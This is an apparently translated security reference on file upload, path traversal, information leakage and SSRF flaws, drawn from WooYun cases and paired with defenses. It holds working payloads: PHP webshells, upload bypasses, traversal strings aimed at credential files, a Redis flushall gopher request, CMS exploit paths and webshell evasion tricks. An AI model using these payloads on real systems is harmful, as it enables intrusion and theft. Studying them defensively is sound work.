# Web Files and Infrastructure Security

>**Source**: Based on insights distilled from 88,636 real-world vulnerability cases in the WooYun vulnerability database, this resource covers three major areas: file uploads (2,711 cases), file traversal/download (50 cases with in-depth analysis), and information leakage (7,337 cases).
>**Methodology**: WooYun Vulnerability Essence Formula + INTJ-style System Analysis Framework

---

## I. File Upload Vulnerability

### 1.1 The Nature of the Vulnerability

```
Attack chain: Upload point discovery → Detection bypass → Path acquisition → Parsing and exploitation → Webshell execution
mission success rate= P(Bypass detection) × P(getpath) × P(Analytical operation)
```

Core contradiction: functional requirements (allowing uploads) versus security requirements (restricting execution). Most defensive measures focus solely on "bypassing detection" and overlook path leakage and parsing configuration vulnerabilities.

### 1.2 Upload Point Recognition

| Upload point type | Frequency | Risk | Typical path |
|-----------|------|------|---------|
| Rich-text editor | 42% | Very high | `/fckeditor/`, `/ewebeditor/`, `/ueditor/` |
| Profile picture upload | 18% | High | `/upload/avatar/`, `/member/uploadfile/` |
| Attachment/Document | 15% | High | `/uploads/`, `/attachment/` |
| Backend Features | 12% | Very High | `/admin/upload/`, `/system/upload/` |
| Import function | 5% | High | `/import/`, `/excelUpload/` |

Editor test path:

| Editor | Test Path | Upload Interface |
|-------|---------|---------|
| FCKeditor | `/FCKeditor/editor/filemanager/browser/default/connectors/test.html` | `/connectors/jsp/connector` |
| eWebEditor | `/ewebeditor/admin/default.jsp` | `/uploadfile/` |
| UEditor | `/ueditor/controller.jsp?action=config` | `/ueditor/controller.jsp` |

### 1.3 Bypass Techniques – File Extensions

Blacklist bypass quick-reference table:

| Tips | PHP | ASP/ASPX | JSP |
|-----|-----|----------|-----|
| Case | `.Php .pHp` | `.Asp .aSp` | `.Jsp .jSp` |
| Double writing | `.pphphp` | `.asaspp` | `.jsjspp` |
| Special suffix | `.php3 .php5 .phtml .phar` | `.asa .cer .cdx` | `.jspx .jspa` |
| Space/Period | `.php .` | `.asp.` | `.jsp.` |
| ::$DATA | N/A | `.asp::$DATA` | N/A |
|%00 truncation | `.php%00.jpg` | `.asp%00.jpg` | `.jsp%00.jpg` |
| Semicolon (IIS) | N/A | `.asp;.jpg` | N/A |
| Line break (Apache) | `.php\x0a` | N/A | N/A |

Methods for bypassing whitelists:

| Technology | Principle | Conditions |
|-----|------|------|
| Vulnerability Analysis | Upload files on the whitelist but they are parsed in a special way | IIS/Apache/Nginx vulnerabilities |
| Apache multiple suffixes | `shell.php.jpg` is parsed as php | Apache multiple suffix configuration |
|%00 truncation | `shell.php%00.jpg` | PHP <5.3.4 |
| Upload configuration file | Uploaded: `.htaccess`/`.user.ini` | Allowed file types: txt/configuration files |
| Image: Ma + LFI | Uploaded image file includes content | An LFI vulnerability is present |

### 1.4 Bypass Techniques – MIME/Content-Type

```
To bypass this, simply modify the Content-Type to the following value:
image/jpeg | image/gif | image/png | image/bmp
application/octet-stream (be in common use)

Example of Burp interception and modification:
Content-Disposition: form-data; name="file"; filename="shell.php"
Content-Type: image/jpeg    <-- Key Amendments
```

### 1.5 Bypass Techniques – File Header/Content Detection

Common file magic numbers:

| Type | Magic Number (Hex) | ASCII |
|-----|-------------------|-------|
| JPEG | `FF D8 FF` | No readable ASCII |
| PNG | `89 50 4E 47` | .PNG |
| GIF | `47 49 46 38` | GIF8 |
| BMP | `42 4D` | BM |
| PDF | `25 50 44 46` | %PDF |
| ZIP | `50 4B 03 04` | PK.. |

Image created by Ma:

```bash
# Method 1: Simply add a file header
GIF89a<?php system($_POST['cmd']); ?>

# Method 2: Merge files
copy /b image.gif+shell.php shell.gif      # Windows
cat image.gif shell.php > shell.gif         # Linux

# Method 3: EXIF injection
exiftool -Comment='<?php system($_GET["cmd"]); ?>' image.jpg
```

### 1.6 Web Server Parsing Vulnerability

```
IIS 5.x/6.0:
  Table of Contents Analysis: /shell.asp/1.jpg     -> Parsed as ASP
  File parsing: shell.asp;.jpg       -> Parsed as ASP
  Analysis of deformity: shell.asp.jpg        -> It may be parsed as ASP.

Apache:
  Multiple suffixes: shell.php.xxx          -> Analyze from right to left
  .htaccess: AddType application/x-httpd-php .jpg
  Line-break parsing: shell.php%0a         -> CVE-2017-15715

Nginx:
  Analysis of deformity: /1.jpg/shell.php     -> cgi.fix_pathinfo=1
  Empty byte: shell.jpg%00.php       -> Vulnerabilities in older versions

Tomcat:
  PUTmethod: PUT /shell.jsp/       -> CVE-2017-12615
```

### 1.7 Analysis of Configuration File Hijacking

```apache
# .htaccess: Configure the system to parse.jpg files as PHP files.
<FilesMatch "\.jpg$">
  SetHandler application/x-httpd-php
</FilesMatch>
```

```ini
# .user.ini (PHP-FPM): Automatically includes the image backdoor.
auto_prepend_file=/var/www/html/uploads/shell.jpg
```

```xml
<!-- web.config (IIS): Enable JPG files to be processed by FastCGI-->
<handlers>
  <add name="PHP" path="*.jpg" verb="*" modules="FastCgiModule"
       scriptProcessor="C:\php\php-cgi.exe" resourceType="Unspecified" />
</handlers>
```

### 1.8 Utilization of Competitive Conditions

```
Principle: There is a time delay between uploading and deletion.
Usage: Multithreaded uploading and access, with malicious code executed before deletion.
Technique: The malicious file first generates a new file in another location; this new file is not deleted by the cleanup mechanism.
```

### 1.9 Defensive Measures

1. Whitelist validation: Only specific file extensions (`.jpg .png .gif .pdf`) are allowed.
2. Multi-layer verification: file extension + MIME type (finfo_file) + file header + getimagesize
3. File renaming: `uniqid + Fixed file extension`, completely remove the original file name.
4. Execution prohibited: Script execution is disabled in the upload directory.
5. Minimum privilege: `chmod 0644`; web users cannot execute anything.
6. Check before store: Verify before storing data; use atomic operations to prevent race conditions.
7. Path hiding: Do not return the full path; use a CDN or randomize the URL.

---

II. File Traversal and File Inclusion

### 2.1 The Nature of the Vulnerability

```
User input space-> [Trust boundary failure] -> File system space
core: The developer believes that"User input = file name", The attacker exploited"User input = path command"
```

### 2.2 Vulnerability Parameter Identification

Most frequently occurring parameter names (by frequency of occurrence):

```
File-related fields: filename, filepath, path, file, filePath, hdfile, inputFile
Download-related terms: download, down, attachment, attach, doc
Reading methods: read, load, get, fetch, open, input
Template types: template, tpl, page, include, temp
General categories: url, src, dir, folder, resource, name
```

High-risk functional points (TOP 5):
1. File download interface (27 times) - `down.php, download.jsp`
2. Document preview feature (17 times) - `view.php, preview.jsp`
3. Attachment Management (6 times) - `attachment.php`
4. Image loading (5 times) - `pic.php, image.jsp`
5. Log Viewing (4 times) - `log.php, viewlog.jsp`

### 2.3 Directory Traversal Payload

Basic traversal:

```bash
../                          # Linuxstandard
..\..\                       # Windows Standards
../../../../../../../etc/passwd
..\..\..\..\..\..\windows\win.ini
```

Encoding bypass:

```bash
# Single-instance URL encoding
%2e%2e%2f  |  %2e%2e%5c  |  ..%2f  |  %2e%2e/

# URL double encoding
%252e%252e%252f  |  ..%252f

# Extremely long Unicode/UTF-8 encoding (specific to GlassFish)
%c0%ae%c0%ae/%c0%af

# hybrid encoding
..%2f  |  %2e%2e/  |  ..%c0%af
```

Special bypass:

```bash
# Empty-byte truncation (PHP <5.3.4 / older versions of Java)
../../../etc/passwd%00.jpg

# Question mark truncation
../../../WEB-INF/web.xml%3f

# Path obfuscation
....//  |  ....\/  |  ..\/  |  ./../../

# Absolute path/protocol bypass
/etc/passwd
file:///etc/passwd
file://localhost/etc/passwd
```

### 2.4 Quick Reference Table of Sensitive File Paths

Linuxsystem:

```bash
/etc/passwd                    # User List (preferred method of verification)
/etc/shadow                    # Password hash
/etc/hosts                     # Host mapping
/root/.ssh/id_rsa              # SSHprivate key
/root/.bash_history            # Command history
/proc/self/environ             # Process environment variables
/etc/nginx/nginx.conf          # Nginxconfigure
/etc/my.cnf                    # MySQLconfigure
```

Windows system:

```bash
C:\windows\win.ini             # System Configuration (preferred method for verification)
C:\boot.ini                    # Startup Configuration (XP/2003)
C:\inetpub\wwwroot\web.config  # IIS Application Configuration
C:\windows\system32\config\sam # SAMdata base
```

Java Web:

```bash
WEB-INF/web.xml                         # Core configuration (recommended for verification)
WEB-INF/classes/jdbc.properties          # Database Configuration
WEB-INF/classes/applicationContext.xml   # Springconfigure
WEB-INF/classes/hibernate.cfg.xml        # Hibernate Configuration
```

PHPapply:

```bash
config.php | config.inc.php | db.php | conn.php    # General Configuration
wp-config.php                           # WordPress
config_global.php | config_ucenter.php  # Discuz
application/config/database.php         # CodeIgniter
```

ASP.NET:

```bash
web.config                 # Core configuration (including connection strings)
../web.config              # Parent Directory Configuration
```

### 2.5 Defensive Measures

```python
import os
def safe_file_access(user_input, base_dir):
    # 1. Path standardization
    full_path = os.path.normpath(os.path.join(base_dir, user_input))
    # 2. Verification within the permitted directory
    if not full_path.startswith(os.path.normpath(base_dir)):
        raise SecurityError("Path traversal detected")
    # 3. Whitelist extensions
    # 4. Verify that the document exists.
    return full_path
```

Key principles: Path normalization (realpath/normpath) → directory boundary validation → whitelist verification → operation with minimum privileges

---

## III. Information Leakage

### 3.1 The Nature of the Vulnerability

```
The essence of information leakage: Attack surface exposure → breach in the trust chain → deep-penetration exploitation
A single leak can cause the entire chain of trust to collapse.
      sound code-> Configuration → Database → Internal Network → Everything is compromised
```

### 3.2 Dictionary of Sensitive File Path Names

Version control leakage:

```bash
# Git leak (highest detection priority)
/.git/config          # Includes the remote repository address
/.git/HEAD            # Current branch
/.git/index           # Temporary Storage Area Index
/.git/logs/HEAD       # Operational Logs

# SVNlet out
/.svn/entries         # SVN 1.6 and below
/.svn/wc.db           # SVN 1.7+ SQLite database

# Tools used: dvcs-ripper, GitHack, svn-extractor
```

Backup file leakage:

```bash
# Compressed archive backup (530 matches found)
/wwwroot.rar | /www.zip | /web.rar | /backup.zip | /site.tar.gz
/{domain}.zip | /{domain}.rar

# SQL Backup (136 matches found)
/backup.sql | /database.sql | /db.sql | /dump.sql

# Configuration backup (101 matches found)
/config.php.bak | /web.config.bak | /.env.bak
/config_global.php.bak
```

Configuration file leak:

```bash
# be in common use
/.env | /.env.local | /.env.production
/config.yml | /config.json | /appsettings.json

# PHP
/config.php | /include/config.php | /data/config.php

# Java/Spring
/WEB-INF/web.xml | /WEB-INF/classes/application.properties
/WEB-INF/classes/jdbc.properties

# .NET
/web.config | /connectionStrings.config
```

Probe/debugging/log files:

```bash
# Probe file
/phpinfo.php | /info.php | /test.php | /probe.php

# log file
/ctp.log | /logs/ctp.log | /debug.log | /storage/logs/

# Management Interface
/phpmyadmin/ | /pma/ | /adminer.php
/swagger-ui.html | /api-docs
/actuator/env                    # Spring Boot
```

### 3.3 Detection Methodology

```
Phase 1 Passive collection: Response headers (Server/X-Powered-By) → error pages → robots.txt → source-code comments/JS
Phase 2 Targeted detection: Version control (`.git/`.svn) → backup files (domain name/date) → sensitive paths
Phase 3: Search Engines – Google Hacking Syntax
```

Quick Guide to Google Hacking:

```
site:target.com filetype:sql | filetype:bak | filetype:zip
site:target.com filetype:env | filetype:log
site:target.com inurl:.git | inurl:.svn
site:target.com inurl:phpinfo | intitle:phpinfo
site:target.com "db_password" | "mysql_connect"
```

### 3.4 Information Utilization Chain

```
Source code leak-> Configuration File → Database Credentials → Database Takeover → Server Privilege Escalation
version control-> Source-code auditing → SQL injection, etc. → administrative privileges → file upload leading to shell access
Configuration leakage-> DBcatenation string-> Database → User Data → Business Takeover
Log leak-> Session  -> Identity hijacking → business data → lateral movement
APIInterface-> Credential/password → decryption → batch control → comprehensive penetration
Third-party credential-> SMS/OSS → verification code → account takeover → data breach
```

### 3.5 Defensive Measures

Nginx Secure Configuration:

```nginx
location ~ /\.(git|svn|env|htaccess|htpasswd) { deny all; return 404; }
location ~ \.(bak|sql|log|config|ini|yml)$ { deny all; return 404; }
location ~* /(backup|bak|old|temp|test|dev)/ { deny all; return 404; }
autoindex off;
server_tokens off;
```

Apache Security Configuration:

```apache
<FilesMatch "\.(git|svn|env|bak|sql|log|config)">
    Order Allow,Deny
    Deny from all
</FilesMatch>
Options -Indexes
ServerSignature Off
```

CI/CD integration: Scan sensitive files before deployment-> Disable. git/ and.svn deployment-> Encrypt configuration files.

---

## IV. SSRF and Protocol Exploitation

### 4.1 Nature of the Vulnerability

```
The essence of SSRF: The server initiates the request on behalf of the user, and the attacker controls the target of the request.
Risk: Internal network scanning → Access to internal services → File reading → Command execution
```

### 4.2 Common Triggers

- The URL parameter in the file download function
- Image loading/proxy functionality
- Web page preview/screenshot feature
- URL Import Feature
- Webhook/Callback Configuration

### 4.3 Agreement Utilization

```bash
# file:// -arbitrary file reading
file:///etc/passwd
file:///C:/windows/win.ini

# dict:// -port scanning/service interaction
dict://127.0.0.1:6379/info     # Redis
dict://127.0.0.1:11211/stats   # Memcached

# gopher:// -Construct an arbitrary TCP request
gopher://127.0.0.1:6379/_*1%0d%0a$8%0d%0aflushall

# http:// -Internal network probing
http://127.0.0.1:8080
http://169.254.169.254/latest/meta-data/  # Cloud metadata
```

### 4.4 Bypass Techniques

```bash
# IP address obfuscation to bypass detection
127.0.0.1 -> 0x7f000001 -> 2130706433 -> 017700000001 -> 127.1
# DNS re-binding: resolve to an external IP address, then quickly switch to 127.0.0.1.
# Short link/302 redirect: Redirects via an external URL to an internal network address.
```

### 4.5 Defensive Measures

1. Whitelist restrictions: Restrict requests based on the target domain name/IP address.
2. Protocol restrictions: Only HTTP/HTTPS are permitted.
3. Internal network isolation: Requests to RFC 1918 addresses and to 127.0.0.1 are prohibited.
4. DNS resolution verification: After resolution, verify again the IP address origin.
5. Disable redirection: or limit the number of redirects and re-validate.

---

## V. Server Configuration Error

### 5.1 Analyzing Configuration Errors

| Issue | Risk | Inspection Method |
|-----|------|---------|
| IIS 6.0 parsing vulnerability remains unpatched | `shell.asp;.jpg` executable | Test by uploading a file with a semicolon in its filename |
| Nginx cgi.fix_pathinfo=1 | `/img.jpg/.php` parsed as PHP | Upload images to access `/img.jpg/x.php` |
| Apache multi-suffix parsing | `shell.php.xxx` parsed | Test uploading files with double extensions |
| Upload executable scripts to the directory | Execute the webshell directly | Upload script files for testing |
| Expand directory listing | Reveal all files | View directory URL |

### 5.2 Permission Configuration Error

| Issue | Risk | Fix |
|-----|------|------|
| Web process runs with high privileges | Directly obtains root privileges after privilege escalation | Runs as a low-privilege user |
| Upload directory with 777 permissions | Arbitrary write + execute | Set permissions to 644/755 |
| Configuration file readable | Credential leakage | Move out of the web directory and restrict permissions |
| No IP restrictions on the management backend | Accessible via the public network | IP whitelist/VPN |

### 5.3 Default Configuration Risks

```bash
# Default administrative backend path
/admin/ | /manager/ | /console/ | /system/
/phpmyadmin/ | /adminer.php

# Default credentials (high-frequency)
admin/admin | admin/123456 | admin/admin123
root/root | test/test

# Default debugging port
8080 (Tomcat) | 9090 (manage) | 3306 (MySQLouter net)
6379 (RedisNo password required) | 27017 (MongoDBNot certified)
```

### 5.4 Spring Boot Actuator Leak

```bash
/actuator/env          # Environment variables (including passwords)
/actuator/configprops  # Configuration properties
/actuator/heapdump     # Heap memory dump (containing sensitive data)
/actuator/mappings     # All URL mappings
```

---

## VI. Comprehensive Practical Checklist

### 6.1 File Upload Testing

- [] Scan common editor paths (FCKeditor/eWebEditor/UEditor)
- [] Disable JavaScript testing for front-end validation
- [] Test extension bypass techniques: case variation, double-character repetition, special suffixes,%00 truncation, and semicolon-based truncation
- [] Modify the Content-Type to image/jpeg
- [] Add the GIF89a file header / Create a GIF image
- [] Identify the server type and test the corresponding DNS resolution vulnerability.
- [] Testing. htaccess/.user.ini upload hijacking and parsing exploitation.
- [] Analyze the file naming conventions and test path traversal attacks.
- [] Test upload under competitive conditions

### 6.2 File Traversal Testing

- [] Identify file-related parameters (filename/path/file/url/download)
- [] Basic traversal: `../../../../../etc/passwd`
- [] Windows testing: `..\..\..\..\..\windows\win.ini`
- [ ] Java Web: `../WEB-INF/web.xml`
- [] URL encoding bypass: `%2e%2e%2f` / double encoding `%252e%252e%252f`
- [] Unicode bypass: `%c0%ae%c0%ae/`
- [] Empty-byte truncation: `../etc/passwd%00.jpg`
- [] Absolute path: `/etc/passwd` / `file:///etc/passwd`

### 6.3 Information Leakage Scanning

- [] Version control: `/.git/config` `/.svn/entries` `/.svn/wc.db`
- [] Backup files: `/wwwroot.rar` `/www.zip` `/backup.sql` `/{domain}.zip`
- [] Configuration backup: `/config.php.bak` `/web.config.bak` `/.env.bak`
- [] Environmental files: `/.env` `/.env.production`
- [] Probe files: `/phpinfo.php` `/info.php` `/test.php`
- [] Log files: `/ctp.log` `/debug.log` `/storage/logs/`
- [] Management interface: `/phpmyadmin/` `/adminer.php` `/swagger-ui.html`
- [ ] Spring Boot: `/actuator/env` `/actuator/heapdump`
- [] Google Hacking syntax-assisted search

### 6.4 SSRF Testing

- [] Identify URL/proxy/callback parameters
- [] Test file:///etc/passwd protocol read access
- [] Test internal network address: http://127.0.0.1:port
- [] Cloud metadata: `169.254.169.254`
- [] IP address transformation bypass: hexadecimal/decimal/abbreviated notation
- [] Bypassing DNS rebinding/302 redirects

---

## Appendix A: Quick Reference Guide to High-Risk CMS Vulnerabilities

| CMS/System | Vulnerability Type | Path | Conditions |
|---------|---------|------|------|
| Wanhu OA ezOffice | Arbitrary Upload | `/defaultroot/dragpage/upload.jsp` |%00 String Truncation |
| Yonyou Collaboration Platform | Upload Any File | `/oaerp/ui/sync/excelUpload.jsp` | Bypass JS + Exploit Filename |
| Kingdee GSiS | Upload Any File | `/kdgs/core/upload/upload.jsp` | Registered Users |
| Jinzhi Education epstar | File traversal | `/epstar/servlet/RaqFileServer?action=open&fileName=/../WEB-INF/web.xml` | No authentication required |
| Zhiyuan OA | Log leakage | `/ctp.log` | Direct access |

## Appendix B: Quick Reference Guide to Techniques for Evading Detection in Webshells

```php
$a = 'as'.'sert'; $a($_POST['x']);                    // Variable concatenation
array_map('ass'.'ert', array($_POST['x']));            // Callback function
$f = create_function('', $_POST['x']); $f();           // Dynamic function
set_exception_handler('system');                        // exception handling
throw new Exception($_POST['cmd']);
```

## Appendix C: General Vulnerability URL Patterns

```bash
# PHP File Traversal
/down.php?filename=../../../etc/passwd
/pic.php?url=[base64Encoding path]

# Iterating through JSP files
/download.jsp?path=../WEB-INF/web.xml
/servlet/RaqFileServer?action=open&fileName=/../WEB-INF/web.xml

# ASP/ASPX file traversal
/DownLoad.aspx?Accessory=../web.config
/download.ashx?file=../../../web.config

# Resinspecific
/resin-doc/resource/tutorial/jndi-appconfig/test?inputFile=/etc/passwd
```

---

>**Supply chain/cloud deployment/framework CVE**→ Migrated to [web-deployment-security.md] (web-deployment-security.md)
>**CORS/GraphQL/HTTP smuggling/WebSocket/OAuth**→ Migrated to [web-modern-protocols.md](web-modern-protocols.md)

* Extracted from the WooYun vulnerability database (88,636 entries) | For security research and defensive reference only*

